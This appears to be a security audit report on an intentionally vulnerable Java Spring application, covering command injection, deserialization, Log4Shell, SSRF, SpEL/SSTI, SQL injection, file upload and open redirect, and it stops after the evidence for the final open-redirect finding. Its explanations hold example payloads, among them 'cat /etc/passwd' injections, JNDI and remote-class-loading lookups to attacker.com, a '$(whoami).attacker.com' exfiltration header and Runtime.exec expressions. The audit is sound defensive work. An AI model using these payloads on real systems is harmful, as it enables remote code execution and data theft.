
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI service exposed on the network
- **File**: `src/main/java/org/joychou/RMI/Server.java:20-22`
- **CWE**: CWE-306
- **Evidence**:
```java
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application starts an RMI registry on the default port 1099 with no authentication, transport-level security (SSL), or access restriction. RMI is inherently deserialization-based: any client that can reach port 1099 can send serialized objects to the registry/endpoint, interact with the exposed remote object, and — if vulnerable gadget classes are present on the classpath — achieve remote code execution via RMI deserialization attacks. Since `createRegistry(1099)` binds without a `RMIClientSocketFactory`/`RMIServerSocketFactory` and without any `java.rmi.server.hostname` or firewall configuration shown, the service is reachable by any host that can access the server, giving untrusted network attackers a direct deserialization attack surface (CWE-502 in combination with CWE-306). Impact includes remote code execution in the context of the server process, or at minimum unauthorized invocation of the exposed remote interface.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:25-31`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The user-controlled `filepath` request parameter is concatenated directly into a command string that is executed by `sh -c`, which interprets shell metacharacters. An attacker can request `/codeinject?filepath=/tmp;cat /etc/passwd` or use backticks/`$(...)`/`&&` to execute arbitrary operating-system commands on the server with the privileges of the application process. The command output is even returned in the HTTP response, giving the attacker a direct read channel to exfiltrate results (files, credentials, environment variables) — full remote code execution.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:40-48`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` HTTP header is concatenated unsanitized into a `sh -c` command string. By sending a request such as `GET /codeinject/host HTTP/1.1` with `Host: hacked by joychou;cat /etc/passwd` (or `Host: $(whoami).attacker.com` for blind exfiltration), an attacker executes arbitrary shell commands on the server. Since headers can be injected via any HTTP client (including via proxy chains or cache poisoning scenarios where an intermediary forwards the request), this yields unauthenticated remote code execution, with output returned in the response body.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Permissive CORS: reflected attacker-controlled Origin with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:25-31`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The endpoint takes the `Origin` request header verbatim and reflects it back as `Access-Control-Allow-Origin` while enabling `Access-Control-Allow-Credentials: true`. An attacker can host a page at `https://evil.com` that performs a cross-origin `fetch("https://victim.com/cors/vuln/origin", {credentials: "include"})`; the browser will attach the victim's session cookies (if the endpoint is authenticated), and because the response whitelists `https://evil.com` with credentials allowed, the attacker's JavaScript can read the full response body. This defeats the Same-Origin Policy and leaks the authenticated user's data to any origin the attacker chooses.

### [LOW] Cross-origin data exposure via wildcard Access-Control-Allow-Origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:33-38`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/setHeader")
public String vuls2(HttpServletResponse response) {
    // 后端设置Access-Control-Allow-Origin为*的情况下，跨域的时候前端如果设置withCredentials为true会异常
    response.setHeader("Access-Control-Allow-Origin", "*");
    return info;
}
```
- **Explanation**: The endpoint responds with `Access-Control-Allow-Origin: *`, allowing script on any website to read the response body via `fetch()` (without credentials). The response contains user PII (`{"name": "JoyChou", "phone": "18200001111"}`). Because wildcard CORS cannot be combined with credentialed requests, the exposure is limited to unauthenticated contexts, hence LOW severity, but any origin can read whatever this endpoint returns for the requesting user's non-credentialed session.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Deserialization of Untrusted User Input (Java Native Serialization)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```java
Cookie cookie = getCookie(request, Constants.REMEMBER_ME_COOKIE);
if (null == cookie) {
    return "No rememberMe cookie. Right?";
}

String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The attacker fully controls the contents of the `rememberMe` cookie, which is Base64-decoded and passed directly to `ObjectInputStream.readObject()` with no class filtering. Any class on the application classpath can be instantiated during deserialization. An attacker can generate a gadget-chain payload (e.g., `ysoserial CommonsCollections5`, as noted in the code's own comment) and send it in the cookie to achieve unauthenticated remote code execution on the server.

### [CRITICAL] Polymorphic Deserialization via Jackson `enableDefaultTyping` Leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```java
@RequestMapping("/jackson")
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The attacker-controlled `payload` request parameter is deserialized with `enableDefaultTyping()`, which allows the JSON to specify arbitrary Java classes to instantiate (`["fully.qualified.ClassName", {...}]` as shown in the comment on line 87). If any gadget classes (e.g., `JndiRealmFactory`, `org.apache.xbean.propertyeditor.JndiConverter`, etc.) are on the classpath, an attacker can trigger JNDI lookup / SSRF / remote code execution by POSTing a crafted JSON payload to `/deserialize/jackson`. This is the classic Jackson polymorphic-type deserialization RCE (CWE-502); safe alternatives are `activateDefaultTyping` with a `PolymorphicTypeValidator` allow-list or avoiding default typing entirely.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson Deserialization RCE via autotype parsing of untrusted request body
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
public String Deserialize(@RequestBody String params) {
    // 将post提交的string转换为json
    JSONObject ob = JSON.parseObject(params);
    return ob.get("name").toString();
}
```
- **Explanation**: The endpoint takes the raw POST body directly from the attacker and passes it to `JSON.parseObject()` with no restriction on `@type` (no `ParserConfig` with a safe autotype whitelist, no `Feature` disabling autotype). On vulnerable fastjson versions (e.g., ≤1.2.24, ≤1.2.47 bypass, etc.), an attacker sends JSON with a `@type` key referencing a dangerous gadget class — for example `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` with a `_bytecodes` payload (exactly the gadget shown in the `main` method of this same file at lines 31–33, which opens Calculator on macOS), or other gadget classes such as `JdbcRowSetImpl` for JNDI injection — causing remote code execution on the server. Impact: full server compromise. Remediation: upgrade fastjson to a patched version, disable autotype (`setAutoTypeSupport(false)`, enable `safeMode`), and never parse raw user input with autotype enabled.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Unrestricted file upload with path traversal via user-controlled filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50-63`
- **CWE**: CWE-22 / CWE-434
- **Evidence**:
```java
// Get the file and save it somewhere
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `singleFileUpload` performs no validation of any kind — no suffix whitelist, no MIME check, no content check — and concatenates the attacker-controlled `file.getOriginalFilename()` directly into the destination path. An attacker can upload *any* file type (e.g., a JSP webshell, `.ssh/authorized_keys`, cron file) and use path traversal sequences in the filename (`../../webapps/ROOT/shell.jsp`, `../../../etc/cron.d/pwn`) to write arbitrary files to arbitrary filesystem locations writable by the application user. This can lead directly to remote code execution or full server compromise.

### [HIGH] Path traversal bypassing picture-upload whitelist
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:89-92,144-145`
- **CWE**: CWE-22
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf("."));
...
String filePath = UPLOADED_FOLDER + fileName;
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Even though `uploadPicture` validates the file suffix, MIME type, and image content, the destination path is built by concatenating the raw `getOriginalFilename()` value. A filename such as `../../opt/webapp/html/shell.jpg` (or a polyglot file that is both a valid image and executable script, e.g., GIF89a-prefixed server-side template content, since only `ImageIO.read` success is checked) passes all three checks while the traversal sequence redirects the write outside `/tmp/`. An attacker gains arbitrary file write (with an image-valid content constraint) at a chosen path, which can still enable RCE depending on where the file lands. The path should be canonicalized and the filename replaced with a server-generated random name.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT signature not verified when parsing token (authentication bypass)
- **File**: `src/main/java/org/joychou/controller/Jwt.java:60`
- **CWE**: CWE-347
- **Evidence**:
```java
@GetMapping("/getName")
public String getNickname(@CookieValue(COOKIE_NAME) String user_cookie) {
    String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
    return "Current jwt user is " + nickname;
}
```
- **Explanation**: The `/jwt/getName` endpoint trusts a fully client-controlled cookie (`USER_COOKIE`) as an authentication credential. `JwtUtils.getNicknameByJavaJwt` decodes the JWT without verifying its signature (it uses decode-only parsing rather than a verified parse), so any attacker can forge an arbitrary token — e.g. `eyJhbGciOiJIUzI1NiJ9.<forged-payload>.<anything>` with `{"nickname":"admin"}` — using `alg: none` or an arbitrary signing key. Since the endpoint derives the identity from the unverified claim, an attacker can impersonate any user, fully bypassing token-based authentication. The token should be validated with a parser that enforces the expected algorithm and signing key before any claim is trusted.

### [LOW] JWT session cookie missing HttpOnly attribute
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT, which acts as a bearer credential, is set without the `HttpOnly` flag, making it readable from client-side JavaScript. If any XSS vulnerability exists in the application, an attacker can exfiltrate the valid token and replay it for the full 24-hour lifetime (`setMaxAge(86400)`) to hijack the user's session. The cookie should be created with `httpOnly(true)` (and ideally a `SameSite` attribute).

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — JNDI lookup injection via unsanitized user input passed to Log4j
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-controlled `token` request parameter is passed directly to a Log4j `logger.error()` call. On vulnerable Log4j versions (2.0-beta9 through 2.14.1, CVE-2021-44228 and related CVE-2021-45046/45105), Log4j performs JNDI lookups on message content, so a request such as `/log4j?token=${jndi:ldap://attacker.com/exploit}` triggers an outbound JNDI lookup to the attacker's LDAP/RMI server. The returned object is deserialized and instantiated, allowing unauthenticated remote code execution on the server (e.g., exfiltrate environment secrets via `${env:...}` or load a malicious class from the attacker-controlled LDAP server). The code's own comment ("Default: error/fatal/off; Fix: Update log4j to lastet version") confirms the default configuration does not mitigate this and that the deployed Log4j dependency is vulnerable. Remediation: upgrade to Log4j 2.17.1+ (or apply vendor backports), and avoid logging raw user-supplied input.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Path Traversal in arbitrary file read endpoint
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
private String getImgBase64(String imgFile) throws IOException {
    ...
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
    }
```
- **Explanation**: The user-controlled `filepath` request parameter is passed directly to `new File(...)`/`Files.readAllBytes(...)` with no validation, canonicalization, or allow-listing. Any unauthenticated attacker can read arbitrary files on the server by sending directory-traversal sequences or absolute paths, e.g. `GET /path_traversal/vul?filepath=../../../../../etc/passwd` (as the code's own comment demonstrates) or `filepath=/etc/shadow`. The file contents are returned Base64-encoded in the HTTP response, giving attackers full arbitrary-file-read, which typically leads to theft of credentials (application config, `.properties` files, private keys) and, depending on deployment, full server compromise. The file existence check at line 44 does not restrict the path in any way.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via Arbitrary QLExpress Expression Evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
System.out.println(express);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint takes the raw HTTP request body and passes it directly to `ExpressRunner.execute()` without any sandboxing or validation. QLExpress is a full scripting/expression language that can instantiate arbitrary classes and invoke arbitrary methods. As even the code's own comment documents (lines 16–18), an attacker can POST a payload such as `new java.net.URLClassLoader([new java.net.URL('http://attacker.com:8888/')]).loadClass('Exploit').newInstance()` to load and execute an attacker-controlled class, achieving unauthenticated remote code execution on the server. Any other capability exposed by QLExpress (e.g., `Runtime.getRuntime().exec(...)`) yields the same RCE impact.

_Note on the `/sec` endpoint_: it enables `QLExpressRunStrategy` method invocation restrictions, but because `QLExpressRunStrategy` applies global static state, if `/vuln1` (which runs unrestricted) is reachable in the same JVM, the protection can be bypassed or is moot for the application as a whole — the insecure `/vuln1` endpoint must be removed for the sandbox to be meaningful.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` with no validation, sanitization, or authorization. Any unauthenticated attacker can send `GET /rce/runtime/exec?cmd=<arbitrary command>` and execute arbitrary operating-system commands on the server, returning the command output in the HTTP response. This is a direct, unauthenticated remote code execution.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: Although the command is passed as an array (avoiding shell metacharacter parsing at the array level), it is handed to `/bin/sh -c`, so the user-controlled `cmd` parameter is interpreted as a full shell command line. An unauthenticated attacker can send `GET /rce/ProcessBuilder?cmd=id` (or any command, including pipes/redirects) to execute arbitrary commands on the host.

### [CRITICAL] Remote Code Execution via Server-Side JavaScript Engine Load
- **File`: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-95
- **Evidence**:
```java
public void jsEngine(String jsurl) throws Exception{
    // js nashorn javascript ecmascript
    ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
    Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
    String cmd = String.format("load(\"%s\")", jsurl);
    engine.eval(cmd, bindings);
}
```
- **Explanation**: The attacker-controlled `jsurl` parameter is injected into a script that is evaluated by the Nashorn JS engine. Nashorn's `load()` can fetch and execute a remote script, and the script has full access to Java classes (e.g., `java.lang.Runtime.getRuntime().exec(...)`), as illustrated in the endpoint's own documented POC. An attacker hosts a malicious JS file, then sends `GET /rce/jscmd?jsurl=http://attacker.com/evil.js` to achieve unauthenticated remote code execution.

### [CRITICAL] Unsafe Deserialization / RCE via SnakeYAML
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows arbitrary Java object instantiation through YAML tags. An attacker can send the classic gadget payload (`!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]` — the endpoint's own comment documents it) to load a remote JAR and execute arbitrary code. The request is unauthenticated, so `GET /rce/vuln/yarm?content=<payload>` yields full RCE. (Contrast with the `/sec/yarm` endpoint using `SafeConstructor`, which correctly mitigates this.)

### [CRITICAL] Arbitrary Code Execution via GroovyShell Evaluation
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-95
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The raw `content` request parameter is evaluated as Groovy code. Groovy provides direct access to the Java runtime, so an unauthenticated attacker can send `GET /rce/groovy?content="id".execute()` (the endpoint's own POC shows `"open -a Calculator".execute()`) to execute arbitrary commands, resulting in full remote code execution.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:64-67`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The attacker-controlled `username` request parameter is concatenated directly into the SQL query and executed with `Statement.executeQuery()`. An attacker can request `/sqli/jdbc/vuln?username=' OR '1'='1` to bypass the WHERE clause and dump all user rows (usernames and passwords are echoed back in the response), or use `UNION SELECT`/stacked-style payloads to extract arbitrary data from the database.

### [CRITICAL] SQL Injection despite PreparedStatement usage (concatenated query)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149-153`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: The query is built by concatenating the attacker-controlled `username` parameter *before* being passed to `prepareStatement`, so no parameterization takes place — the PreparedStatement offers no protection. The request `/sqli/jdbc/ps/vuln?username=joychou' or 'a'='a` (as noted in the code's own comment) injects into the query, allowing authentication bypass and full data extraction.

### [HIGH] SQL Injection through MyBatis mapper (unsafe `${}` interpolation)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:181-184`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw user-supplied `username` is passed to `findByUserNameVuln01`, which the code's documentation confirms builds the query as `select * from users where username = 'joychou' or '1'='1'` (i.e., MyBatis `${}` string interpolation rather than `#{}` parameter binding). An attacker can inject arbitrary SQL conditions or `UNION SELECT` payloads via `/sqli/mybatis/vuln01?username=...` to dump the entire users table, including password hashes.

### [HIGH] SQL Injection in LIKE-clause mapper via `${}` interpolation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:191-194`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The user-controlled `username` is interpolated into a LIKE query (`select * from users where username like '%joychou' or '1'='1%'` per the code comment), leaving the quote unescaped. An attacker can break out of the LIKE string literal with a single quote and append arbitrary boolean/UNION expressions via `/sqli/mybatis/vuln02?username=...`, extracting all rows and columns from the database.

### [HIGH] SQL Injection in ORDER BY clause via `${}` interpolation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:201-204`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated into the `ORDER BY` clause (`select * from users order by id desc--` per the code comment) with no validation — the safe `SecurityUtil.sqlFilter` is only applied in the separate `sec04` endpoint. Since `ORDER BY` cannot be parameterized, an attacker can inject arbitrary SQL expressions such as `/sqli/mybatis/orderby/vuln03?sort=(select sleep(5))` for time-based blind data extraction, or `sort=1;--` style payloads depending on driver behavior, to exfiltrate or manipulate query results.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF via user-controlled URL with no validation (URLConnection)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` request parameter is passed directly to `HttpUtils.URLConnection` with no protocol, host, or IP validation and no SSRF hook. An attacker can request `file:///etc/passwd` (reading local files, response is returned to the attacker), `http://169.254.169.254/latest/meta-data/` (cloud metadata credential theft), or internal-only services. Redirect following is enabled, so even an allowlist on the initial URL could be bypassed via a redirect. The response body is echoed back, making this a fully exploitable, readable SSRF.

### [CRITICAL] SSRF via user-controlled URL with no validation (HttpURLConnection)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: Same issue as above — attacker-controlled `url` is fetched server-side without any security check (no `SecurityUtil.isHttp`, no `startSSRFHook`). Exploitable for internal network scanning, cloud metadata access, and local file read depending on supported protocols, with the response returned to the attacker.

### [HIGH] Arbitrary protocol SSRF / arbitrary file read via URL.openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```java
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
outputStream = response.getOutputStream();
while ((length = inputStream.read(bytes)) > 0) {
    outputStream.write(bytes, 0, length);
}
```
- **Explanation**: The raw `url` parameter is used to build a `java.net.URL` and `openStream()` is called with no protocol or host validation and no SSRF hook. Because `new URL(...)` supports `file`, `ftp`, `jar`, `http`, `netdoc`, etc., an attacker can stream `/etc/passwd` (`?url=file:///etc/passwd`), source files, or configuration with secrets, and the file contents are written directly into the HTTP response — a direct arbitrary file read / full SSRF primitive including internal network access.

### [HIGH] SSRF via user-controlled URL with no validation (HttpAsyncClients)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: No validation or SSRF hook is applied to `url` before the server issues the request. An attacker can pivot to internal hosts, access cloud instance metadata, or scan the internal network, with the HTTP response body returned in the server response.

### [HIGH] SSRF via user-controlled URL with redirect-following RestTemplate
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Unlike `vuln1` (which uses `RequestHttpBanRedirects`), this endpoint uses `httpService.RequestHttp` with no URL validation and redirect following enabled. Even if the initial host were restricted, an attacker could point the URL at an external server that 302-redirects to `http://169.254.169.254/` or an internal service, bypassing any host-based check; the response is returned to the attacker.

### [HIGH] SSRF via user-controlled URL with no validation (Hutool HttpUtil.get)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The `url` parameter is passed straight to `HttpUtil.get()` with no scheme/host/IP validation and no SSRF hook. Attackers can make the server request arbitrary internal or external resources (cloud metadata, internal admin panels) and read the response body.

### [MEDIUM] DNS rebinding TOCTOU bypass of SSRF check
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint performs a check-then-use pattern: `checkSSRFWithoutRedirect` resolves the hostname and validates the first resolution, but `HttpUtil.get(url)` performs a second, independent DNS resolution when making the request. Since the JVM's DNS caching is effectively disabled (TTL set to 0 here, and `networkaddress.cache.ttl` is 0 for security-manager-less JVMs by default), an attacker controlling a DNS server can return a safe public IP during the check and an internal IP (e.g., `127.0.0.1`, `169.254.169.254`) during the actual fetch, bypassing the SSRF protection and reaching internal services.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The user-supplied `template` request parameter is passed directly to `Velocity.evaluate()`, which parses and executes it as a Velocity template. An attacker can inject Velocity directives/expressions that invoke arbitrary Java methods, e.g. `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("...")`, achieving unauthenticated remote code execution on the server. The endpoint is mapped to `/ssti/velocity` with no authentication or input validation, so any user who can reach the endpoint can execute arbitrary operating-system commands. The fix, as noted in the code comment, is to never pass untrusted input into the template itself — render a fixed template with the user input bound as context variables instead.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection in `/spel/vuln1`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:25-28`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement) / CWE-95 (Eval Injection)
- **Evidence**:
```
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The attacker-controlled request parameter `value` is parsed and evaluated as a SpEL expression using the default `SpelExpressionParser` with no evaluation context restrictions. An attacker sends `?value=T(java.lang.Runtime).getRuntime().exec("calc")` (or `new java.lang.ProcessBuilder(...).start()`) to achieve arbitrary command execution on the server (RCE). Since `StandardEvaluationContext` semantics are used by default, type references, constructors, and method invocations are all permitted. Impact: full server compromise.

### [CRITICAL] SpEL Template Injection in `/spel/vuln2`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:36-42`
- **CWE**: CWE-917 / CWE-95
- **Evidence**:
```
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: Although the input is parsed as a template, the `StandardEvaluationContext` grants full SpEL capabilities (type references, constructors, method calls). An attacker submits the payload wrapped in the template delimiters, e.g. `?value=#{T(java.lang.Runtime).getRuntime().exec("sh -c $@|sh 0 echo whoami")}`, and the embedded expression is executed, resulting in unauthenticated remote code execution.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring view "redirect:" prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-controlled `url` parameter is concatenated directly to the Spring `"redirect:"` view name. When `url` is an absolute URL (e.g., `http://evil.com`) or a protocol-relative URL (`//evil.com`), Spring issues a redirect to the attacker-controlled site. An attacker can craft links such as `https://victim-app/urlRedirect/redirect?url=https://evil.com/phish` that abuse the trusted application's domain to phish users or deliver malware, harming the application's reputation and users. This endpoint performs no validation (unlike the `/sendRedirect/sec` endpoint that uses `SecurityUtil.checkURL`).

### [HIGH] Open Redirect via attacker-controlled Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:43-45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` request parameter is set verbatim as the `Location` header with a 301 status. Any external URL supplied by the attacker (e.g., `?url=https://evil.com`) causes browsers to follow the redirect to the attacker's site. Because the redirect originates from the legitimate application's domain, attackers can use it in phishing emails or in OAuth/token-leakage chains. The value is never validated against a whitelist or scheme check.

### [HIGH] Open Redirect via response.sendRedirect with unvalidated user input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:55-56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
